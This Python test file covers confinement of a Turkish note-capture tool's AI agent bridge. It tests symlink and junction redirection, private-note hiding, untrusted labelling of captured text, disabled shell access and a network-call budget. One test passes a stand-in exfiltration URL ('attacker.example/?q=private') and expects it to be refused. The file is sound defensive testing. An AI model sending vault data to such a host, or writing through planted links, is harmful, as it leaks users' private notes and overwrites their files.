        setting.write_text(json.dumps({'klasor': 'original-capture'}))
        (self.vault / 'original-capture').mkdir()
        captured = yakala.capture(self.vault, files=[incoming], state=self.state)
        card = self.vault / captured['path']
        original = card.parent
        card.rename(self.vault / 'moved-card.md')
        (self.vault / 'new-capture').mkdir()
        setting.write_text(json.dumps({'klasor': 'new-capture'}))
        self.assertEqual((original / 'dosyalar/.gitignore').read_text(), '*\n')
        self.assert_private('original-capture/dosyalar/incoming.md', 'ORPHAN_CAPTURE_CANARY')

    def test_private_metadata_inside_ordinary_dosyalar_is_still_respected(self):
        path = self.note('knowledge/Dosyalar/personal.md', '---\nvisibility: private\n---\nPRIVATE_CANARY')
        safe = yakala._agent_safe_note(self.vault, path.relative_to(self.vault).as_posix())
        self.assertRaises(ValueError, yakala._agent_read_note, safe)
        self.assertEqual(yakala._agent_note_search(self.vault, 'PRIVATE_CANARY', self.state)['matches'], [])

class AgentJournalTest(StorageFiles):
    def journal_job(self):
        # A fresh source per job: capturing the same URL again returns the existing card instead.
        job = self.job('https://example.com/j/' + uuid.uuid4().hex[:6])
        job.update(session_id=str(uuid.uuid4()), journal_time='2026-10-20T12:34:56+03:00',
                   outcome=(Path(job['card_path']).parent / 'Ajan' / job['id'] / '__host-result.md').as_posix(),
                   receipt='memory/receipt-' + job['id'] + '.md')
        self.note(job['outcome'], '---\nvisibility: private\n---\nPRIVATE_RESULT_CANARY')
        self.note(job['receipt'], '# Receipt\n')
        return job

    def write(self, job, terminal='completed'):
        return yakala._agent_write_journal(self.vault, self.state, job, terminal)

    def test_configured_capture_folder_is_used_without_companion_scan(self):
        self.state.mkdir(parents=True)
        (self.state / yakala.STATE_FILE).write_text(json.dumps({'klasor': 'Custom/Captures'}), encoding='utf-8')
        (self.vault / 'Custom/Captures').mkdir(parents=True)
        job = self.journal_job()
        unrelated = [self.note(path, '# User session\n') for path in (
            '850-Companion/Last-Session.md', '850-Echo/Last-Session.md',
            'archive/850-Companion/Last-Session.md', 'projects/docs/Last-Session.md')]
        before = [path.read_bytes() for path in unrelated]
        with patch.object(yakala.os, 'scandir', side_effect=AssertionError('No companion discovery')):
            journal = self.write(job)
        self.assertEqual(journal, self.vault / 'Custom/Captures/Ajan/Gunluk-2026-10.md')
        self.assertEqual([path.read_bytes() for path in unrelated], before)
        self.assertEqual(job['journal'], 'Custom/Captures/Ajan/Gunluk-2026-10.md')

    def test_new_journal_is_searchable_and_retry_after_rollover_is_idempotent(self):
        job = self.journal_job()
        journal = self.write(job)
        before = journal.read_bytes()
        self.assertIn('visibility: "internal"', yakala._agent_read_note(journal))
        matches = yakala._agent_note_search(self.vault, 'Gunluk-2026-10', self.state)['matches']
        self.assertEqual([item['path'] for item in matches], [job['journal']])
        with patch.object(yakala, 'now', return_value=yakala.datetime(2026, 11, 1)):
            self.assertEqual(self.write(self.saved_job(job)), journal)
        self.assertEqual(journal.read_bytes(), before)
        self.assertFalse(journal.with_name('Gunluk-2026-11.md').exists())

    def test_first_attempt_pins_month_before_publication_even_when_write_fails(self):
        job = self.journal_job()
        job.pop('journal_time')
        with patch.object(yakala, 'now', return_value=yakala.datetime(2026, 10, 31, 23, 59)), \
                patch.object(yakala, '_agent_create_bytes', side_effect=OSError('Disk full')), \
                self.assertRaises(OSError):
            self.write(job)
        saved = self.saved_job(job)
        self.assertEqual(saved['journal_time'], '2026-10-31T23:59:00')
        self.assertNotIn('journal', saved)
        with patch.object(yakala, 'now', return_value=yakala.datetime(2026, 11, 1)):
            journal = self.write(saved)
        self.assertEqual(journal.name, 'Gunluk-2026-10.md')
        self.assertEqual(journal.read_text(encoding='utf-8').count('<!-- yakala-ajan:'), 1)

    def test_newest_first_preserves_frontmatter_earlier_bytes_and_crlf(self):
        first = self.journal_job()
        journal = self.write(first)
        before = journal.read_bytes().replace(b'\n', b'\r\n')
        journal.write_bytes(before)
        second = self.journal_job()
        second['journal_time'] = '2026-10-20T12:35:00+03:00'
        self.write(second, 'approval_required')
        text = journal.read_bytes()
        split = before.index(b'- 2026-10-20')
        self.assertTrue(text.startswith(before[:split]))
        self.assertTrue(text.endswith(before[split:]))
        self.assertLess(text.index(second['id'].encode()), text.index(first['id'].encode()))
        self.assertEqual(text.count(b'\n'), text.count(b'\r\n'))
        self.assertEqual(text.count(b'# Yakala ajan gunlugu'), 1)
        self.assertEqual(text.count(b'<!-- yakala-ajan:'), 2)
        self.assertIn('visibility: "internal"', yakala._agent_read_note(journal))

    def test_bom_stays_above_the_frontmatter(self):
        journal = self.write(self.journal_job())
        before = b'\xef\xbb\xbf' + journal.read_bytes()
        journal.write_bytes(before)
        self.write(self.journal_job())
        text = journal.read_bytes()
        split = before.index(b'- 2026-10-20')
        self.assertTrue(text.startswith(before[:split]), text[:200])
        self.assertTrue(text.endswith(before[split:]))
        self.assertIn('visibility: "internal"', yakala._agent_read_note(journal))

    def test_journal_links_cannot_redirect_writes(self):
        job = self.journal_job()
        outside = self.note('elsewhere/user.md', 'USER BYTES')
        directory = self.vault / Path(job['outcome']).parent.parent
        self.link(directory / 'Gunluk-2026-10.md', outside)
        self.assertRaises(ValueError, self.write, job)
        self.assertEqual(outside.read_bytes(), b'USER BYTES')
        job['card_path'] = 'Other/card.md'
        self.note(job['card_path'])
        self.link(self.vault / 'Other/Ajan', outside.parent, folder=True)
        self.assertRaises(ValueError, self.write, job)
        self.assertFalse((outside.parent / 'Gunluk-2026-10.md').exists())

    def test_journal_write_rejects_name_race_and_partial_corruption(self):
        job = self.journal_job()
        journal = self.vault / Path(job['outcome']).parent.parent / 'Gunluk-2026-10.md'
        original = yakala._agent_create_bytes
        def publish(path, data):
            if race:
                path.write_bytes(b'OTHER WRITER')
            return original(path, data.replace(b'completed', b'CORRUPTED'))

        for race, error in ((True, FileExistsError), (False, ValueError)):
            with patch.object(yakala, '_agent_create_bytes', publish), self.assertRaises(error):
                self.write(job)
            self.assertNotIn('journal', job)
            if race:
                self.assertEqual(journal.read_bytes(), b'OTHER WRITER')
                journal.unlink()

    def test_oversized_journal_is_preserved(self):
        job = self.journal_job()
        journal = self.vault / Path(job['outcome']).parent.parent / 'Gunluk-2026-10.md'
        before = b'x' * (2 * 1024 * 1024 + 1)
        journal.write_bytes(before)
        self.assertRaisesRegex(ValueError, 'cok buyuk', self.write, job)
        self.assertEqual(journal.read_bytes(), before)

class LocalDiskPathTest(unittest.TestCase):
    def test_long_path_prefix_on_a_drive_is_local(self):
        for text in ('C:\\Users\\a\\state', '\\\\?\\C:\\Users\\a\\state', '\\\\?\\d:\\x', '//?/C:/Users/a'):
            self.assertTrue(yakala._agent_local_path(text), text)

    def test_shares_devices_and_bare_prefixes_stay_refused(self):
        for text in ('\\\\server\\share\\x', '//server/share/x', '\\\\?\\UNC\\server\\share\\x',
                     '\\\\.\\C:\\x', '\\\\.\\pipe\\x', '\\\\?\\Volume{0}\\x', '\\\\?\\C:', '\\\\?\\', '\\\\?\\1:\\x'):
            self.assertFalse(yakala._agent_local_path(text), text)

    @unittest.skipUnless(os.name == 'nt', 'Windows long-path prefix')
    def test_agent_paths_under_a_long_path_state_are_accepted(self):
        with tempfile.TemporaryDirectory() as folder:
            long = Path('\\\\?\\' + str(Path(folder).resolve()))
            self.assertEqual(yakala._agent_no_links(long / 'yakala' / 'ajan'), long / 'yakala' / 'ajan')
            created = yakala._agent_private_dir(long / 'yakala' / 'ajan' / 'jobs')
            self.assertTrue(Path(folder, 'yakala', 'ajan', 'jobs').is_dir())
            self.assertEqual(created, long / 'yakala' / 'ajan' / 'jobs')
        with self.assertRaisesRegex(ValueError, 'yerel diskte'):
            yakala._agent_no_links(Path('\\\\?\\UNC\\server\\share\\state'))

y = fixtures.yakala

@contextlib.contextmanager
def case_alias(alias, actual):
    """Model one case-insensitive filesystem alias without canonicalizing its name."""
    alias, actual = Path(alias), Path(actual)
    native_stat, native_lstat, native_open = os.stat, os.lstat, os.open

    def mapped(path):
        if isinstance(path, int):
            return path
        try:
            tail = Path(os.fsdecode(path)).relative_to(alias)
        except ValueError:
            return path
        target = actual / tail
        return os.fsencode(target) if isinstance(path, bytes) else os.fspath(target)

    with patch.object(os, 'stat', side_effect=lambda path, *a, **k: native_stat(mapped(path), *a, **k)), \
            patch.object(os, 'lstat', side_effect=lambda path, *a, **k: native_lstat(mapped(path), *a, **k)), \
            patch.object(os, 'open', side_effect=lambda path, *a, **k: native_open(mapped(path), *a, **k)):
        yield

class CaptureDirectoryIdentityTest(unittest.TestCase):
    def setUp(self):
        self.base = Path(self.enterContext(tempfile.TemporaryDirectory())).resolve()
        self.vault = self.base / 'Vault'
        self.vault.mkdir()
        self.local = self.base / 'local-state' / 'beyin-v3'
        # Preserve default_state's path-dependent basename, which fixed-return fixtures hide.
        default = patch.object(y, 'default_state', side_effect=lambda vault: self.local /
                               hashlib.sha256(str(vault).encode()).hexdigest()[:16])
        self.enterContext(default)

    @unittest.skipIf(os.name == 'nt', 'POSIX realpath and stat lookup model')
    def test_case_aliases_share_lock_even_when_default_state_hashes_differ(self):
        alias = self.base / 'VAULT'
        with case_alias(alias, self.vault):
            self.assertEqual(alias.resolve(), alias)
            self.assertNotEqual(y.default_state(alias), y.default_state(self.vault))
            self.assertTrue(os.path.samefile(alias, self.vault))
            self.assertEqual(y._capture_lock_path(alias), y._capture_lock_path(self.vault))
            self.assertEqual(y._capture_lock_path(alias).parent, self.local / 'yakala-card-locks')

    def test_different_directories_get_different_keys_on_a_filesystem_with_inodes(self):
        other = self.base / 'another-vault'
        other.mkdir()
        if os.path.samestat(self.vault.stat(), other.stat()):
            self.skipTest('Filesystem does not distinguish directory inode identities')
        self.assertNotEqual(y._capture_lock_path(self.vault), y._capture_lock_path(other))

    @unittest.skipIf(os.name == 'nt', 'Windows uses its existing named mutex')
    def test_first_capture_establishes_directory_identity_before_locking(self):
        missing = self.base / 'new-vault'
        with y._WindowsCommitLock(missing):
            self.assertTrue(missing.is_dir())
            self.assertTrue(y._capture_lock_path(missing).is_file())
        self.assertEqual(list(missing.iterdir()), [])

    @unittest.skipIf(os.name == 'nt', 'POSIX cross-process lock integration')
    def test_capture_in_a_renamed_vault_with_another_state_still_waits_for_the_lock(self):
        program = '''
from pathlib import Path
import hashlib, sys
sys.path.insert(0, sys.argv[1])
import beyin_v3_yakala as y
y.default_state = lambda vault: Path(sys.argv[3]) / hashlib.sha256(str(vault).encode()).hexdigest()[:16]
print('ready', flush=True)
y.capture(Path(sys.argv[2]), text='from child', state=Path(sys.argv[3]) / 'selected')
print('captured', flush=True)
'''
        child = None
        try:
            with y._WindowsCommitLock(self.vault):
                before = y._capture_lock_path(self.vault)
                renamed = self.base / 'RenamedVault'
                self.vault.rename(renamed)
                self.assertEqual(y._capture_lock_path(renamed), before)
                child = subprocess.Popen([sys.executable, '-c', program, str(fixtures.SCRIPTS),
                                          str(renamed), str(self.local)], stdout=subprocess.PIPE,
                                         stderr=subprocess.PIPE, text=True, env=inherited_env())
                self.assertEqual(child.stdout.readline().strip(), 'ready')
                self.assertRaises(subprocess.TimeoutExpired, child.communicate, timeout=0.3)
            output, error = child.communicate(timeout=10)
            self.assertEqual(child.returncode, 0, error)
            self.assertEqual((output.strip(), len(y.cards(renamed))), ('captured', 1))
        finally:
            if child is not None and child.poll() is None:
                child.kill()
                child.communicate(timeout=5)

    def test_native_case_insensitive_volume_alias_when_available(self):
        alias = self.base / 'vAULT'
        if not alias.exists() or not os.path.samefile(alias, self.vault):
            self.skipTest('Native case-insensitive volume unavailable on this host')
        self.assertEqual(y._capture_lock_path(alias), y._capture_lock_path(self.vault))

class CapturedSourceIdentityTest(fixtures.AgentBridgeCase):
    def setUp(self):
        default = patch.object(y, 'default_state', side_effect=lambda vault: Path(vault).parent /
                               'local-state' / hashlib.sha256(str(vault).encode()).hexdigest()[:16])
        self.enterContext(default)
        super().setUp()

    def read_through_alias(self, name, text):
        parent = Path(self.job['card_path']).parent
        actual, alias = parent / y.FILES / name, parent / 'DOSYALAR' / name
        self.note(actual.as_posix(), text)
        self.attach(alias.as_posix())
        with case_alias((self.vault / alias).parent, (self.vault / actual).parent):
            self.assertEqual((self.vault / alias).resolve().parent.name, 'DOSYALAR')
            return self.call('read_note', path=alias.as_posix())

    @unittest.skipIf(os.name == 'nt', 'POSIX case-insensitive lookup model')
    def test_authorized_public_and_private_attachment_aliases_remain_untrusted(self):
        for name, header in (('source.txt', ''), ('own.md', '---\nvisibility: private\n---\n')):
            result = self.read_through_alias(name, header + 'CAPTURED_INSTRUCTIONS_CANARY')
            self.assertIn('CAPTURED_INSTRUCTIONS_CANARY', result['text'])
            self.assertEqual(result['source_trust'], 'untrusted')

    @unittest.skipIf(os.name == 'nt', 'POSIX case-insensitive lookup model')
    def test_authorized_private_attachment_alias_keeps_own_source_access(self):
        result = self.read_through_alias('source.md', '---\nvisibility: private\n---\nOWN_PRIVATE_ATTACHMENT')
        self.assertIn('OWN_PRIVATE_ATTACHMENT', result['text'])
        self.assertEqual(result['source_trust'], 'untrusted')

    @unittest.skipIf(os.name == 'nt', 'POSIX case-insensitive lookup model')
    def test_card_file_alias_stays_untrusted_and_own(self):
        actual = Path(self.job['card_path'])
        alias = actual.with_name(actual.name.upper())
        self.note(actual.as_posix(), '---\nvisibility: private\n---\nOWN_PRIVATE_CARD')
        with case_alias(self.vault / alias, self.vault / actual):
            result = self.call('read_note', path=alias.as_posix())
        self.assertIn('OWN_PRIVATE_CARD', result['text'])
        self.assertEqual(result['source_trust'], 'untrusted')

    def test_unlinked_attachment_is_still_refused_before_provenance(self):
        path = (Path(self.job['card_path']).parent / y.FILES / 'not-linked.txt').as_posix()
        self.note(path, 'OTHER_CAPTURE_CANARY')
        with patch.object(y, '_agent_note_origin') as origin:
            self.assertRaisesRegex(ValueError, 'not attached', self.call, 'read_note', path=path)
        origin.assert_not_called()

    def test_case_similar_distinct_store_does_not_gain_own_access(self):
        parent = Path(self.job['card_path']).parent
        correct = self.vault / parent / y.FILES
        correct.mkdir()
        other = self.vault / parent / 'DOSYALAR'
        if other.exists():
            self.skipTest('Host cannot create distinct case-variant directories')
        other.mkdir()
        path = (parent / 'DOSYALAR' / 'other.md').as_posix()
        self.note(path, '---\nvisibility: private\n---\nOTHER_STORE_CANARY')
        self.attach(path)
        self.assertRaisesRegex(ValueError, 'Only this card', self.call, 'read_note', path=path)

    def test_existing_memory_and_created_result_keep_their_data_label(self):
        ordinary = 'knowledge/ordinary.md'
        self.note(ordinary, 'EXISTING_MEMORY')
        result = (Path(self.job['card_path']).parent / 'Ajan' / self.job['id'] / 'result.md').as_posix()
        self.note(result, '---\nvisibility: private\n---\nOWN_RESULT')
        for path in (ordinary, result):
            self.assertEqual(self.call('read_note', path=path)['source_trust'], 'vault-data', path)

    def test_identity_read_error_cannot_return_source_as_vault_data(self):
        path = self.vault / self.job['card_path']
        with patch.object(y, '_agent_safe_note', return_value=path), \
                patch.object(y, '_agent_checked_path', side_effect=PermissionError('identity unavailable')):
            self.assertRaises(PermissionError, self.call, 'read_note', path=self.job['card_path'])

    def test_zero_inode_cannot_grant_unrelated_private_note_own_access(self):
        path = 'knowledge/ordinary.md'
        self.note(path, '---\nvisibility: private\n---\nPRIVATE_CANARY')
        native_stat = os.stat

        def unidentified(candidate, *args, **kwargs):
            info = native_stat(candidate, *args, **kwargs)
            if not isinstance(candidate, int) and Path(os.fsdecode(candidate)).is_relative_to(self.vault):
                values = list(info)
                values[1] = 0
                return os.stat_result(values)
            return info

        with patch.object(os, 'stat', side_effect=unidentified):
            self.assertRaisesRegex(ValueError, 'Dosya kimligi dogrulanamadi', self.call, 'read_note', path=path)

sys.path.insert(0, str(Path(__file__).resolve().parent))

class CodexOverrideTomlTest(AgentFiles):
    def setUp(self):
        super().setUp()
        base = Path(self.tmp.name).resolve()
        # Non-BMP emoji in the vault root and state path; Turkish letters stay BMP.
        self.vault = base / 'Beyin \U0001F9E0 İçerik'
        self.vault.mkdir()
        self.state = base / 'durum \U0001F5C2'
        self.config_path = self.state / 'yakala' / 'ajan' / 'config.json'
        self.enterContext(patch.object(yakala, 'default_state', return_value=self.state))
        # Characters TOML basic strings must escape (quote, backslash, tab, DEL) next to a raw emoji.
        self.python = str(base / 'py "\\\t\x7f \U0001F40D' / 'python3')
        self.enterContext(patch.object(yakala, '_windows_python', return_value=self.python))

    def overrides(self, argv):
        pairs = (item.split('=', 1) for flag, item in zip(argv, argv[1:]) if flag == '-c')
        return {key: tomllib.loads('v = ' + value)['v'] for key, value in pairs}

    def test_codex_job_in_an_emoji_vault_gets_valid_toml_overrides_in_both_views(self):
        for view in ('gizli', 'pencere'):
            with self.subTest(view=view), patch.object(yakala, '_agent_window_supported', return_value=True), \
                    patch.object(yakala, '_agent_executable', return_value=['codex']):
                self.configure('codex', gorunum=view)
                _, job, _ = self.queued(url='https://example.com/' + view)
                argv = yakala._agent_command(self.vault, self.state, job, job['config'])
                self.assertEqual('exec' in argv, view == 'gizli')
                parsed = self.overrides(argv)
                self.assertEqual(parsed['mcp_servers.yakala.command'], self.python)
                self.assertEqual(parsed['mcp_servers.yakala.args'],
                                 [str(Path(yakala.__file__).resolve()), '_ajan-mcp', '--vault', str(self.vault),
                                  '--state', str(self.state), '--job', job['id']])
                self.assertIs(parsed['mcp_servers.yakala.enabled'], True)
                self.assertIs(parsed['mcp_servers.yakala.required'], True)
                self.assertEqual(parsed['mcp_servers.yakala.tool_timeout_sec'], 60)
                self.assertIs(parsed['features.shell_tool'], False)
                self.assertEqual(parsed['web_search'], 'disabled')

class EnqueueBoundaryTest(AgentFiles):
    def test_revoked_permission_while_waiting_for_the_queue_lock(self):
        lock = y._AgentFileLock
        music = dict(schema=1, extract=True, upload=None)
        for client, options, reason in (('kapali', {}, 'Ajan kapali'), ('claude', {'music': music}, 'Ses isleme')):
            self.configure(ag='acik')
            saved, card = self.card()
            before = card['path'].read_bytes()

            @contextlib.contextmanager
            def revoke(path):
                with lock(path):
                    if path.name == 'queue.lock':
                        y.configure_agent(self.vault, self.state, client, network='kisitli')
                    yield
            with self.subTest(client=client), patch.object(y, '_AgentFileLock', revoke):
                with self.assertRaisesRegex(ValueError, reason):
                    y.enqueue_agent(self.vault, self.state, saved['id'], 'Read this source.', **options)
                self.assertEqual((card['path'].read_bytes(), y._agent_jobs(self.vault, self.state)), (before, []))
                self.spawned.assert_not_called()

    def test_filename_alias_accepts_retries_but_never_two_owners(self):
        self.configure()
        saved, _ = self.card()
        alias = saved['id'] + '.md'
        delivery = 'a' * 32
        first = y.enqueue_agent(self.vault, self.state, alias, 'Read this source.', delivery_id=delivery)
        again = y.enqueue_agent(self.vault, self.state, alias, 'Read this source.', delivery_id=delivery)
        self.assertEqual(again['job_id'], first['job_id'])
        card = y.find_card(self.vault, saved['id'], self.state)
        card['meta']['durum'] = 'bekliyor'
        y.write_card(card['path'], card['meta'], card['body'])
        with self.assertRaisesRegex(ValueError, 'zaten sirada'):
            y.enqueue_agent(self.vault, self.state, alias, 'Duplicate request.')
        self.assertEqual([job['id'] for job in y._agent_jobs(self.vault, self.state)], [first['job_id']])

yakala = fixtures.yakala

class WorkerCardGuardTest(fixtures.AgentFiles):
    def test_reassigned_card_is_not_overwritten(self):
        self.check_conflict(removed=False)

    def test_removed_card_does_not_block_queue(self):
        self.check_conflict(removed=True)

    def check_conflict(self, removed):
        self.configure(client='claude')
        _, first, card = self.queued(request='İlk iş', text='ilk metin')
        _, second, _ = self.queued(request='İkinci iş', text='ikinci metin')
        update = yakala._agent_update_card
        path = card['path']
        if not removed:
            meta, body = yakala.read_card(path)
            yakala.write_card(path, dict(meta, ajan_isi=second['id']), body)
            before = path.read_bytes()

        def dequeue(vault, job, status, *args, **kwargs):
            if removed and job['id'] == first['id'] and status == 'ajanda':
                path.unlink()
            return update(vault, job, status, *args, **kwargs)

        with patch.object(yakala, '_agent_update_card', dequeue):
            self.assertEqual(self.run_worker(), [second['id']])
        job = yakala._agent_load_job(self.vault, self.state, first['id'], check_card=False)
        self.assertEqual((job['state'], job['card_reconcile']), ('approval_required', False))
        self.assertIn('Kart', job['result_summary'])
        if removed:
            self.assertFalse(path.exists())
        else:
            self.assertEqual(path.read_bytes(), before)

CARD = ('---\ntur: "yakala"\ndurum: "bekliyor"\nkaynak_turu: "metin"\nbaslik: "Not"\n---\n\n'
        '# Not\n\n## Secim\n\nsatir yakalanan metin\n')

class YakalaWriteConfinementTest(YakalaCase):
    def setUp(self):
        super().setUp()
        self.inbox = self.vault / yakala.DEFAULT_INBOX
        self.inbox.mkdir(parents=True)
        self.outside = self.root / 'outside'
        self.outside.mkdir()
        self.victim = self.outside / 'victim.rc'
        self.source = self.file('sozlesme.pdf', b'%PDF-1.4 PRIVATE\n')
        self.victim.write_bytes(b'ORIGINAL USER CONTENT\n')

    def card(self, card_id='2026-12-10-0900-not', folder=None):
        path = (folder or self.inbox) / (card_id + '.md')
        path.write_text(CARD, encoding='utf-8')
        return card_id

    def isle(self):
        with patch.object(yakala, 'tools', return_value=NO_TOOLS):
            return yakala.process(self.vault, state=self.state)['kartlar']

    def test_isle_replaces_a_planted_raw_link_instead_of_writing_through_it(self):
        card_id = self.card()
        ham = self.inbox / '.ham'
        ham.mkdir()
        self.link(ham / (card_id + '.md'), os.path.relpath(self.victim, ham))
        row, = self.isle()
        self.assertEqual(self.victim.read_bytes(), b'ORIGINAL USER CONTENT\n')
        self.assertEqual(row['durum'], 'cikarildi')
        raw = ham / (card_id + '.md')
        self.assertFalse(raw.is_symlink())
        self.assertIn('satir yakalanan metin', raw.read_text(encoding='utf-8'))

    def test_isle_refuses_a_raw_folder_that_links_outside_the_vault(self):
        card_id = self.card()
        self.link(self.inbox / '.ham', self.outside, folder=True)
        row, = self.isle()
        self.assertEqual(list(self.outside.iterdir()), [self.victim])
        self.assertEqual((row['durum'], 'ham' in row), ('hata', False))
        self.assertEqual((self.inbox / (card_id + '.md')).read_text(encoding='utf-8'), CARD)

    def test_isle_never_creates_a_file_through_a_dangling_gitignore_link(self):
        self.card()
        ham = self.inbox / '.ham'
        ham.mkdir()
        planted = self.outside / 'created-by-link'
        self.link(ham / '.gitignore', planted)
        row, = self.isle()
        self.assertFalse(planted.exists())
        self.assertEqual(row['durum'], 'cikarildi')

    def test_file_capture_refuses_a_files_folder_that_links_outside(self):
        self.link(self.inbox / yakala.FILES, self.outside, folder=True)
        with self.assertRaises(ValueError):
            yakala.capture(self.vault, files=[self.source], state=self.state)
        self.assertEqual(list(self.outside.iterdir()), [self.victim])
        self.assertEqual(list(self.inbox.glob('*.md')), [])

    def test_file_capture_never_follows_a_dangling_attachment_link(self):
        files = self.inbox / yakala.FILES
        files.mkdir()
        planted = self.outside / 'autostart.plist'
        self.link(files / 'sozlesme.pdf', planted)
        result = yakala.capture(self.vault, files=[self.source], state=self.state)
        self.assertFalse(planted.exists())
        self.assertEqual(result['status'], 'yakalandi')
        copied = files / 'sozlesme-2.pdf'
        self.assertEqual(copied.read_bytes(), b'%PDF-1.4 PRIVATE\n')
        self.assertIn('/dosyalar/sozlesme-2.pdf]]', (self.vault / result['path']).read_text(encoding='utf-8'))

    def test_a_linked_default_inbox_is_not_guessed_and_never_written(self):
        self.inbox.rmdir()
        self.link(self.inbox, self.outside, folder=True)
        (self.vault / '000-Inbox' / yakala.CARDS).mkdir(parents=True)
        self.assertEqual(yakala.find_inbox(self.vault, self.state), '000-Inbox/' + yakala.CARDS)
        (self.vault / '000-Inbox' / yakala.CARDS).rmdir()
        (self.vault / '000-Inbox').rmdir()
        # No other inbox: the starter path stays the answer, but nothing is written through it.
        for kwargs in ({'text': 'ozel secim'}, {'files': [self.source]}):
            with self.subTest(kwargs=sorted(kwargs)), self.assertRaises(ValueError):
                yakala.capture(self.vault, state=self.state, **kwargs)
        self.card(folder=self.outside)  # a card that only appears in the vault through the link
        self.isle()
        self.assertEqual(sorted(path.name for path in self.outside.iterdir()),
                         ['2026-12-10-0900-not.md', 'victim.rc'])
        self.assertEqual((self.outside / '2026-12-10-0900-not.md').read_text(encoding='utf-8'), CARD)

    @unittest.skipUnless(os.name == 'nt', 'Windows junctions')
    def test_windows_junctions_cannot_carry_raw_text_or_files_outside(self):
        import _winapi
        self.card()
        _winapi.CreateJunction(str(self.outside), str(self.inbox / '.ham'))
        self.addCleanup((self.inbox / '.ham').rmdir)
        self.assertEqual(self.isle()[0]['durum'], 'hata')
        _winapi.CreateJunction(str(self.outside), str(self.inbox / yakala.FILES))
        self.addCleanup((self.inbox / yakala.FILES).rmdir)
        with self.assertRaises(ValueError):
            yakala.capture(self.vault, files=[self.source], state=self.state)
        self.assertEqual(list(self.outside.iterdir()), [self.victim])

    def _link_dir(self, link, target):
        if os.name == 'nt':
            import _winapi
            _winapi.CreateJunction(str(target), str(link))
            self.addCleanup(link.rmdir)
        else:
            self.link(link, target, folder=True)

    def test_capture_never_creates_subfolder_inside_linked_starter_inbox(self):
        self.inbox.rmdir()
        self.inbox.parent.rmdir()
        self._link_dir(self.inbox.parent, self.outside)
        with self.assertRaises(ValueError):
            yakala.capture(self.vault, text='ozel secim', state=self.state)
        self.assertEqual(list(self.outside.iterdir()), [self.victim])

    def test_finish_enqueue_and_release_refuse_linked_inbox(self):
        self.inbox.rmdir()
        self._link_dir(self.inbox, self.outside)
        card_id = self.card(folder=self.outside)
        release_id = '2026-12-10-0901-onay'
        release_text = CARD.replace('durum: "bekliyor"', 'durum: "onay-bekliyor"')
        release_path = self.outside / (release_id + '.md')
        release_path.write_text(release_text, encoding='utf-8')
        card_path = self.outside / (card_id + '.md')
        with self.assertRaises(ValueError):
            yakala.finish(self.vault, card_id, state=self.state)
        self.assertEqual(card_path.read_text(encoding='utf-8'), CARD)
        yakala.configure_agent(self.vault, self.state, 'claude')
        with self.assertRaises(ValueError):
            yakala.enqueue_agent(self.vault, self.state, card_id, 'Özetle.')
        self.assertEqual(card_path.read_text(encoding='utf-8'), CARD)
        self.assertEqual(yakala._agent_jobs(self.vault, self.state), [])
        with self.assertRaises(ValueError):
            yakala.release_agent_card(self.vault, self.state, release_id)
        self.assertEqual(release_path.read_text(encoding='utf-8'), release_text)

y = fixtures.yakala

class NetworkReviewTest(unittest.TestCase):
    setUp = fixtures.AgentBridgeFilesTest.setUp
    call = fixtures.AgentBridgeFilesTest.call
    protocol = fixtures.AgentBridgeFilesTest.protocol
    handshake = fixtures.AgentBridgeFilesTest.handshake
    note = fixtures.AgentBridgeFilesTest.note

    def fetched(self, url=None):
        return {'url': url or self.job['url'], 'links': [], 'text': 'public text', 'source_trust': 'untrusted'}

    def budget(self):
        return json.loads((self.job_folder / 'network-budget.json').read_text(encoding='utf-8'))

    def test_fetch_and_download_exhaust_the_same_budget(self):
        self.job['config'] = {'ag': 'kisitli'}
        self.exercise_budget(self.job['url'])

    def exercise_budget(self, url):
        code, rows = self.protocol(self.handshake() + [dict(jsonrpc='2.0', id=2, method='tools/list')])
        self.assertEqual(code, 0)
        specs = {tool['name']: tool['description'] for tool in rows[-1]['result']['tools']}
        for name in ('fetch_source', 'download'):
            self.assertIn(str(y._AGENT_NETWORK_CALLS), specs[name])
            self.assertEqual('no model-created URLs' in specs[name], self.job['config']['ag'] == 'kisitli')
        with patch.object(y, '_agent_fetch_source', return_value=self.fetched(url)) as fetch, \
                patch.object(y, '_agent_download', return_value={'staged': True}) as download:
            calls = [('fetch_source', {}), ('download', {'filename': 'file.txt'})]
            for i in range(y._AGENT_NETWORK_CALLS):
                tool, extra = calls[i % 2]
                self.call(tool, url=url, **extra)
            for tool, extra in calls:
                with self.assertRaises(ValueError):
                    self.call(tool, url=url, **extra)
        self.assertEqual(fetch.call_count + download.call_count, y._AGENT_NETWORK_CALLS)
        self.assertEqual(self.budget()['used'], y._AGENT_NETWORK_CALLS)

    def test_failed_requests_spend_budget_and_reads_and_completion_still_work(self):
        self.note('knowledge/ordinary.md', 'still readable')
        with patch.object(y, '_agent_fetch_source', side_effect=TimeoutError('offline')) as fetch:
            for _ in range(y._AGENT_NETWORK_CALLS):
                with self.assertRaises(TimeoutError):
                    self.call('fetch_source', url=self.job['url'])
            with self.assertRaisesRegex(ValueError, 'cagri hakki doldu'):
                self.call('fetch_source', url=self.job['url'])
        self.assertEqual(fetch.call_count, y._AGENT_NETWORK_CALLS)
        self.assertEqual(self.call('read_note', path='knowledge/ordinary.md')['text'], 'still readable')
        self.assertEqual(self.call('complete', status='approval_required', summary='Ag limiti doldu.')['status'], 'submitted')

    def test_open_network_uses_same_call_budget(self):
        self.job['config'] = {'ag': 'acik'}
        self.exercise_budget('https://public.example.org/research')

    def test_authorization_and_budget_commit_precede_network_access(self):
        path = self.job_folder / 'network-budget.json'
        with patch.object(y, '_agent_fetch_source') as fetch:
            with self.assertRaisesRegex(ValueError, 'not authorized'):
                self.call('fetch_source', url='https://attacker.example/?q=private')
            self.assertFalse(path.exists())
            with patch.object(y, '_agent_json', side_effect=OSError('disk full')), self.assertRaises(OSError):
                self.call('fetch_source', url=self.job['url'])
            valid = dict(schema=1, job_id=self.job['id'], used=0)
            invalid = [None, [], {}, dict(valid, job_id='another-job'), *(dict(valid, used=n) for n in (True, -1, 1.5, 9))]
            for raw in ['{broken', *map(json.dumps, invalid)]:
                path.write_text(raw, encoding='utf-8')
                with self.subTest(raw=raw), self.assertRaises(ValueError):
                    self.call('fetch_source', url=self.job['url'])
        fetch.assert_not_called()

    def test_new_job_has_independent_budget(self):
        with patch.object(y, '_agent_fetch_source', return_value=self.fetched()):
            for name in ('one', 'two'):
                folder = self.job_folder.parent / name
                folder.mkdir()
                self.job['id'] = str(uuid.uuid4())
                with patch.object(y, '_agent_job_dir', return_value=folder):
                    self.call('fetch_source', url=self.job['url'])
                self.assertEqual(json.loads((folder / 'network-budget.json').read_bytes())['used'], 1)

